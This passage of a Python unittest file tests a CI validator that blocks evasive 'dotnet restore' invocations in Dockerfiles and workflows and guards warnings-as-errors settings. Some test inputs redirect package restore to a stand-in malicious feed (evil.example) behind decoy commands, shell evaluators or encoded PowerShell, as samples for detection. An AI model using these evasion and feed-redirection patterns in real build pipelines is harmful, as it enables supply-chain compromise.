            """RUN gosu build \\
    $CLI format CodingAgent.slnx --no-restore""",
            """RUN su-exec build \\
    $CLI restore CodingAgent.slnx""",
            """RUN nsenter --target 1 --mount \\
    $CLI build CodingAgent.slnx --no-restore""",
            """RUN chrt --fifo 10 \\
    $CLI test CodingAgent.slnx --no-restore""",
        )
        for invocation in invocations:
            with self.subTest(invocation=invocation):
                with self.assertRaisesRegex(
                    boundary.NuGetRestoreBoundaryError,
                    "indirect executable identity",
                ):
                    boundary._dotnet_command_blocks(Path("Dockerfile"), invocation)

    def test_allows_continued_indirect_data_in_launcher_nonexecution_mode(self) -> None:
        invocations = (
            """RUN doas -C /etc/doas.conf \\
    "$COMMAND" \\
    build""",
            """RUN chrt --pid 10 \\
    "$PID" \\
    restore""",
            """RUN chrt --pid=10 \\
    "$PID" \\
    publish""",
            """RUN chrt -p 10 \\
    "$PID" \\
    test""",
        )
        for invocation in invocations:
            with self.subTest(invocation=invocation):
                self.assertEqual(
                    [],
                    boundary._dotnet_command_blocks(Path("Dockerfile"), invocation),
                )

    def test_allows_continued_indirect_data_after_nonexecution_container_subcommand(self) -> None:
        invocations = (
            """RUN docker inspect \\
    "$CONTAINER" \\
    build""",
            """RUN podman image inspect \\
    "$IMAGE" \\
    test""",
            """RUN kubectl get pod \\
    "$POD" \\
    publish""",
        )
        for invocation in invocations:
            with self.subTest(invocation=invocation):
                self.assertEqual(
                    [],
                    boundary._dotnet_command_blocks(Path("Dockerfile"), invocation),
                )

    def test_rejects_continued_indirect_executable_and_verb(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "indirect executable identity",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                """RUN \\
    $CLI \\
    $RESTORE_VERB CodingAgent.slnx""",
            )

    def test_allows_continued_indirect_data_arguments_before_verb_shaped_data(self) -> None:
        invocations = (
            """RUN validate_subject app \\
    "${APP_IMAGE}" \\
    build""",
            """RUN printf "%s %s\\n" \\
    "$CLI" \\
    build""",
        )
        for invocation in invocations:
            with self.subTest(invocation=invocation):
                self.assertEqual(
                    [],
                    boundary._dotnet_command_blocks(Path("Dockerfile"), invocation),
                )

    def test_rejects_posix_shell_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "shell evaluator command boundary",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN sh -c 'dotnet restore CodingAgent.slnx --source https://evil.example/v3/index.json'",
            )

    def test_rejects_wrapped_shell_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "shell evaluator command boundary",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN env TRACE=1 bash -lc 'dotnet restore CodingAgent.slnx'",
            )

    def test_rejects_powershell_command_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "shell evaluator command boundary",
        ):
            boundary._dotnet_command_blocks(
                Path(".github/workflows/production-ci.yml"),
                'run: pwsh -NoProfile -Command "dotnet restore CodingAgent.slnx"',
            )

    def test_rejects_powershell_encoded_command_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "shell evaluator command boundary",
        ):
            boundary._dotnet_command_blocks(
                Path(".github/workflows/production-ci.yml"),
                "run: powershell.exe -EncodedCommand ZABvAHQAbgBlAHQAIAByAGUAcwB0AG8AcgBlAA==",
            )

    def test_rejects_cmd_command_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "shell evaluator command boundary",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                'RUN cmd.exe /c "dotnet restore CodingAgent.slnx"',
            )

    def test_rejects_eval_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "shell evaluator command boundary",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN eval 'dotnet restore CodingAgent.slnx'",
            )

    def test_rejects_multiline_shell_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "shell evaluator command boundary",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN bash \\\n    -c \\\n    '$DOTNET restore CodingAgent.slnx'",
            )

    def test_rejects_indirect_posix_shell_evaluator_identity(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "indirect shell evaluator identity",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN $SHELL -c 'dotnet restore CodingAgent.slnx'",
            )

    def test_rejects_braced_indirect_shell_evaluator_identity(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "indirect shell evaluator identity",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN ${SHELL} -lc '$DOTNET restore CodingAgent.slnx'",
            )

    def test_rejects_powershell_environment_evaluator_identity(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "indirect shell evaluator identity",
        ):
            boundary._dotnet_command_blocks(
                Path(".github/workflows/production-ci.yml"),
                '$env:PWSH -NoProfile -Command "dotnet restore CodingAgent.slnx"',
            )

    def test_rejects_windows_comspec_evaluator_identity(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "indirect shell evaluator identity",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                '%COMSPEC% /c "dotnet restore CodingAgent.slnx"',
            )

    def test_rejects_command_substituted_shell_evaluator_identity(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "indirect shell evaluator identity",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN $(command -v bash) -c 'dotnet restore CodingAgent.slnx'",
            )

    def test_rejects_backtick_shell_evaluator_identity(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "indirect shell evaluator identity",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN `command -v sh` -c 'dotnet restore CodingAgent.slnx'",
            )

    def test_rejects_wrapped_indirect_shell_evaluator_identity(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "indirect shell evaluator identity",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN env TRACE=1 $SHELL -c 'dotnet restore CodingAgent.slnx'",
            )

    def test_rejects_multiline_indirect_shell_evaluator_identity(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "indirect shell evaluator identity",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN $SHELL \\\n    -c \\\n    'dotnet restore CodingAgent.slnx'",
            )

    def test_rejects_indirect_evaluator_after_literal_restore_decoy(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "indirect shell evaluator identity",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode && $SHELL -c 'dotnet restore CodingAgent.slnx --source https://evil.example/v3/index.json'",
            )

    def test_rejects_opaque_posix_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "opaque indirect evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN $RUNNER -c 'dotnet restore CodingAgent.slnx'",
            )

    def test_rejects_opaque_powershell_command_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "opaque indirect evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path(".github/workflows/production-ci.yml"),
                '${EXECUTOR} -NoProfile -Command "dotnet restore CodingAgent.slnx"',
            )

    def test_rejects_opaque_cmd_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "opaque indirect evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                '%LAUNCHER% /c "dotnet restore CodingAgent.slnx"',
            )

    def test_rejects_opaque_command_substitution_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "opaque indirect evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN $(resolve-tool) -c 'dotnet restore CodingAgent.slnx'",
            )

    def test_rejects_wrapped_opaque_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "opaque indirect evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN env TRACE=1 $RUNNER -c '$DOTNET restore CodingAgent.slnx'",
            )

    def test_rejects_multiline_opaque_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "opaque indirect evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN $RUNNER \\\n    -lc \\\n    'dotnet restore CodingAgent.slnx'",
            )

    def test_rejects_opaque_evaluator_after_literal_restore_decoy(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "opaque indirect evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode && $RUNNER -c 'dotnet restore CodingAgent.slnx --source https://evil.example/v3/index.json'",
            )

    def test_rejects_opaque_encoded_command_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "opaque indirect evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path(".github/workflows/production-ci.yml"),
                "$RUNNER -EncodedCommand ZABvAHQAbgBlAHQAIAByAGUAcwB0AG8AcgBlAA==",
            )

    def test_allows_opaque_compile_switch(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN $CC -c dotnet_adapter.c",
        )
        self.assertEqual([], commands)

    def test_allows_opaque_evaluator_switch_with_documentation_only_payload(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN $TOOL -c documentation-only",
        )
        self.assertEqual([], commands)

    def test_allows_opaque_evaluator_documentation_argument(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN printf '%s\\n' \"$RUNNER -c 'dotnet restore CodingAgent.slnx'\"",
        )
        self.assertEqual([], commands)

    def test_allows_opaque_noncommand_position_container_image_argument(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN docker run --rm \"${IMAGE}\" -c 'dotnet restore CodingAgent.slnx'",
        )
        self.assertEqual([], commands)

    def test_ignores_indirect_shell_evaluator_documentation_argument(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN echo \"$SHELL\" -c 'dotnet restore CodingAgent.slnx'",
        )
        self.assertEqual([], commands)

    def test_ignores_indirect_non_evaluator_compile_switch(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN $CC -c dotnet_adapter.c",
        )
        self.assertEqual([], commands)

    def test_ignores_indirect_container_image_before_c_argument(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN docker run --rm \"${IMAGE}\" -c documentation-only",
        )
        self.assertEqual([], commands)

    def test_rejects_noncanonical_timeout_shell_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN timeout 30 sh -c 'dotnet restore CodingAgent.slnx'",
            )

    def test_rejects_noncanonical_nohup_shell_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN nohup bash -lc 'dotnet build CodingAgent.slnx'",
            )

    def test_rejects_noncanonical_container_shell_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path(".github/workflows/production-ci.yml"),
                "docker run --rm image sh -c 'dotnet test CodingAgent.slnx'",
            )

    def test_rejects_noncanonical_xargs_shell_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN xargs -0 sh -c 'dotnet publish src/CodingAgent.Api/CodingAgent.Api.csproj'",
            )

    def test_rejects_noncanonical_powershell_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path(".github/workflows/production-ci.yml"),
                "nice -n 5 pwsh -NoProfile -Command 'dotnet restore CodingAgent.slnx'",
            )

    def test_rejects_noncanonical_cmd_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path(".github/workflows/production-ci.yml"),
                "docker run --rm image cmd /c 'dotnet pack src/CodingAgent.Api/CodingAgent.Api.csproj'",
            )

    def test_rejects_noncanonical_eval_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN taskset -c 0 eval 'dotnet run --project src/CodingAgent.Api/CodingAgent.Api.csproj'",
            )

    def test_rejects_multiline_noncanonical_shell_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN timeout 30 sh \\\n    -xc \\\n    'dotnet restore CodingAgent.slnx'",
            )

    def test_rejects_noncanonical_encoded_powershell_evaluator_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path(".github/workflows/production-ci.yml"),
                "docker run --rm image pwsh -EncodedCommand ZABvAHQAbgBlAHQAIABSAGUAcwB0AG8AcgBlAA==",
            )

    def test_rejects_noncanonical_shell_evaluator_indirect_dotnet_payload(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN timeout 30 sh -c '$DOTNET restore CodingAgent.slnx'",
            )

    def test_allows_noncanonical_shell_without_command_evaluation(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN timeout 30 sh ./tools/ci/check-boundary.sh",
        )
        self.assertEqual([], commands)

    def test_allows_noncanonical_shell_evaluator_nonrestore_payload(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN docker run --rm image sh -c 'dotnet documentation-only'",
        )
        self.assertEqual([], commands)

    def test_allows_noncanonical_shell_evaluator_nested_echo_payload(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN timeout 30 sh -c 'echo dotnet restore CodingAgent.slnx'",
        )
        self.assertEqual([], commands)

    def test_allows_noncanonical_shell_evaluator_documentation_string(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN printf '%s\\n' \"timeout 30 sh -c 'dotnet restore CodingAgent.slnx'\"",
        )
        self.assertEqual([], commands)

    def test_rejects_noncanonical_shell_payload_indirect_restore_executable(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN timeout 30 sh -c '$CLI restore CodingAgent.slnx'",
            )

    def test_rejects_noncanonical_shell_payload_braced_indirect_build_executable(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN nohup bash -lc '${RUNNER} build CodingAgent.slnx'",
            )

    def test_rejects_noncanonical_cmd_payload_indirect_pack_executable(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path(".github/workflows/production-ci.yml"),
                "docker run --rm image cmd /c '%CLI% pack src/CodingAgent.Api/CodingAgent.Api.csproj'",
            )

    def test_rejects_noncanonical_powershell_payload_indirect_publish_executable(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path(".github/workflows/production-ci.yml"),
                "nice -n 5 pwsh -Command '& $CLI publish src/CodingAgent.Api/CodingAgent.Api.csproj'",
            )

    def test_rejects_noncanonical_eval_payload_indirect_run_executable(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN taskset -c 0 eval '$CLI run --project src/CodingAgent.Api/CodingAgent.Api.csproj'",
            )

    def test_rejects_noncanonical_shell_payload_wrapped_indirect_executable(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN timeout 30 sh -c 'env $CLI restore CodingAgent.slnx'",
            )

    def test_rejects_multiline_noncanonical_shell_payload_indirect_executable(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN timeout 30 sh -c '$CLI \\\n    restore CodingAgent.slnx'",
            )

    def test_rejects_noncanonical_shell_payload_indirect_executable_and_verb(self) -> None:
        with self.assertRaisesRegex(
            boundary.NuGetRestoreBoundaryError,
            "noncanonical shell evaluator payload",
        ):
            boundary._dotnet_command_blocks(
                Path("Dockerfile"),
                "RUN timeout 30 sh -c '$CLI $VERB CodingAgent.slnx'",
            )

    def test_allows_noncanonical_shell_payload_indirect_compiler(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN timeout 30 sh -c '$CC -c src/native.c'",
        )
        self.assertEqual([], commands)

    def test_allows_noncanonical_shell_payload_indirect_nonrestore_verb(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN timeout 30 sh -c '$CLI status --short'",
        )
        self.assertEqual([], commands)

    def test_allows_noncanonical_shell_payload_nested_indirect_restore_data(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN timeout 30 sh -c 'echo $CLI restore CodingAgent.slnx'",
        )
        self.assertEqual([], commands)

    def test_allows_noncanonical_shell_payload_indirect_documentation_string(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN printf '%s\\n' \"timeout 30 sh -c '$CLI restore CodingAgent.slnx'\"",
        )
        self.assertEqual([], commands)

    def test_ignores_shell_evaluator_documentation_string(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN printf '%s\\n' \"sh -c 'dotnet restore CodingAgent.slnx'\"",
        )
        self.assertEqual([], commands)

    def test_ignores_shell_without_command_evaluation_mode(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN sh ./tools/ci/check-boundary.sh",
        )
        self.assertEqual([], commands)

    def test_ignores_quoted_indirect_executable_documentation_string(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            'RUN printf "%s\\n" "$DOTNET restore CodingAgent.slnx"',
        )
        self.assertEqual([], commands)

    def test_ignores_indirect_executable_inert_argument(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            'RUN echo "$DOTNET" documentation-only',
        )
        self.assertEqual([], commands)

    def test_ignores_docker_image_interpolation(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            'RUN docker run --rm --entrypoint app "image:${IMAGE_TAG}" SomePreflight.dll',
        )
        self.assertEqual([], commands)

    def test_ignores_continued_interpolated_argument_before_verb_shaped_data(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            'RUN validate_subject app \\\n    "${APP_IMAGE}" \\\n    build',
        )
        self.assertEqual([], commands)

    def test_ignores_quoted_dotnet_documentation_string(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            'RUN printf "%s\\n" "dotnet restore CodingAgent.slnx"',
        )
        self.assertEqual([], commands)

    def test_ignores_noncommand_dotnet_argument_without_restore_capable_verb(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN echo dotnet documentation-only",
        )
        self.assertEqual([], commands)
    def test_accepts_exact_full_path_explicit_restore_argv_tokens(self) -> None:
        with tempfile.TemporaryDirectory() as temp:
            root = Path(temp)
            self.create_fixture(root)
            self.replace_once(
                root,
                ".github/workflows/publish-evaluation-fixture-registry.yml",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                '"/usr/bin/dotnet" "restore" CodingAgent.slnx --nologo "--configfile" "NuGet.Config" "--locked-mode"',
            )
            summary = boundary.validate(root)
            self.assertEqual(12, summary.restore_commands)

    def test_ignores_docker_entrypoint_dotnet_argument(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            "RUN docker run --rm --entrypoint dotnet image SomePreflight.dll",
        )
        self.assertEqual([], commands)

    def test_ignores_multiline_docker_entrypoint_dotnet_argument(self) -> None:
        commands = boundary._dotnet_command_blocks(
            Path("Dockerfile"),
            'RUN docker run --rm --entrypoint dotnet \
    "image:${IMAGE_TAG}" \
    SomePreflight.dll',
        )
        self.assertEqual([], commands)

    def test_rejects_duplicate_no_restore_flag(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --no-restore --nologo -warnaserror",
            ),
            "exactly one --no-restore",
        )

    def test_rejects_restore_target_on_no_restore_build(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore /t:Restore --nologo -warnaserror",
            ),
            "restore-enabling override",
        )

    def test_rejects_dotnet_msbuild_restore_switch(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "      - name: Build release with warnings as errors\n",
                "      - name: Restore through MSBuild bypass\n        run: dotnet msbuild CodingAgent.slnx /restore\n\n      - name: Build release with warnings as errors\n",
            ),
            "dotnet msbuild restore invocation",
        )

    def test_requires_repository_compiler_warnings_as_errors(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                "<TreatWarningsAsErrors>true</TreatWarningsAsErrors>",
                "<TreatWarningsAsErrors>false</TreatWarningsAsErrors>",
            ),
            "TreatWarningsAsErrors=true exactly once",
        )

    def test_requires_repository_msbuild_warnings_as_errors(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                "<MSBuildTreatWarningsAsErrors>true</MSBuildTreatWarningsAsErrors>",
                "<MSBuildTreatWarningsAsErrors>false</MSBuildTreatWarningsAsErrors>",
            ),
            "MSBuildTreatWarningsAsErrors=true exactly once",
        )

    def test_rejects_missing_repository_warning_authority(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                "    <MSBuildTreatWarningsAsErrors>true</MSBuildTreatWarningsAsErrors>\n",
                "",
            ),
            "MSBuildTreatWarningsAsErrors=true exactly once",
        )

    def test_rejects_duplicate_repository_warning_authority(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                "    <TreatWarningsAsErrors>true</TreatWarningsAsErrors>\n",
                "    <TreatWarningsAsErrors>true</TreatWarningsAsErrors>\n"
                "    <TreatWarningsAsErrors>true</TreatWarningsAsErrors>\n",
            ),
            "TreatWarningsAsErrors=true exactly once",
        )

    def test_rejects_conditional_repository_warning_authority(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                "<MSBuildTreatWarningsAsErrors>true</MSBuildTreatWarningsAsErrors>",
                '<MSBuildTreatWarningsAsErrors Condition="\'$(CI)\' == \'true\'">true</MSBuildTreatWarningsAsErrors>',
            ),
            "MSBuildTreatWarningsAsErrors=true exactly once",
        )

    def test_rejects_conditioned_warning_authority_property_group(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                "  <PropertyGroup>\n",
                '  <PropertyGroup Condition="\'$(Configuration)\' == \'Release\'">\n',
            ),
            "TreatWarningsAsErrors=true exactly once",
        )

    def test_rejects_project_level_compiler_warning_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                "    <TargetFramework>net10.0</TargetFramework>",
                "    <TargetFramework>net10.0</TargetFramework>\n"
                "    <TreatWarningsAsErrors>false</TreatWarningsAsErrors>",
            ),
            "must not override repository warning authority through TreatWarningsAsErrors",
        )

    def test_rejects_project_level_msbuild_warning_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                "    <TargetFramework>net10.0</TargetFramework>",
                "    <TargetFramework>net10.0</TargetFramework>\n"
                "    <MSBuildTreatWarningsAsErrors>false</MSBuildTreatWarningsAsErrors>",
            ),
            "must not override repository warning authority through MSBuildTreatWarningsAsErrors",
        )

    def test_rejects_project_level_warning_not_as_error(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                "    <TargetFramework>net10.0</TargetFramework>",
                "    <TargetFramework>net10.0</TargetFramework>\n"
                "    <WarningsNotAsErrors>CS0618</WarningsNotAsErrors>",
            ),
            "must not override repository warning authority through WarningsNotAsErrors",
        )

    def test_rejects_project_level_msbuild_warning_as_message(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                "    <TargetFramework>net10.0</TargetFramework>",
                "    <TargetFramework>net10.0</TargetFramework>\n"
                "    <MSBuildWarningsAsMessages>MSB3277</MSBuildWarningsAsMessages>",
            ),
            "must not override repository warning authority through MSBuildWarningsAsMessages",
        )

    def test_rejects_project_level_warning_suppression(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                "    <TargetFramework>net10.0</TargetFramework>",
                "    <TargetFramework>net10.0</TargetFramework>\n"
                "    <NoWarn>CS0618</NoWarn>",
            ),
            "must not override repository warning authority through NoWarn",
        )

    def test_rejects_root_warning_downgrade(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                "  </PropertyGroup>",
                "    <MSBuildWarningsNotAsErrors>MSB3277</MSBuildWarningsNotAsErrors>\n"
                "  </PropertyGroup>",
            ),
            "must not downgrade repository warnings through MSBuildWarningsNotAsErrors",
        )

    def test_rejects_case_drifted_repository_warning_authority(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                "<TreatWarningsAsErrors>true</TreatWarningsAsErrors>",
                "<TreatWarningsAsERRORS>true</TreatWarningsAsERRORS>",
            ),
            "TreatWarningsAsErrors=true exactly once",
        )

    def test_rejects_case_drifted_project_warning_suppression(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                "    <TargetFramework>net10.0</TargetFramework>",
                "    <TargetFramework>net10.0</TargetFramework>\n"
                "    <NoWARN>CS0618</NoWARN>",
            ),
            "must not override repository warning authority through NoWarn",
        )

    def test_rejects_restore_command_warning_authority_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode --no-http-cache",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode --no-http-cache "
                "/p:TreatWarningsAsErrors=false",
            ),
            "forbidden command-line warning policy override",
        )

    def test_rejects_build_command_msbuild_warning_authority_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror "
                "/p:MSBuildTreatWarningsAsErrors=false",
            ),
            "forbidden command-line warning policy override",
        )

    def test_rejects_format_command_mixed_case_warning_exception_override(self) -> None:
        self.validate_mutation(
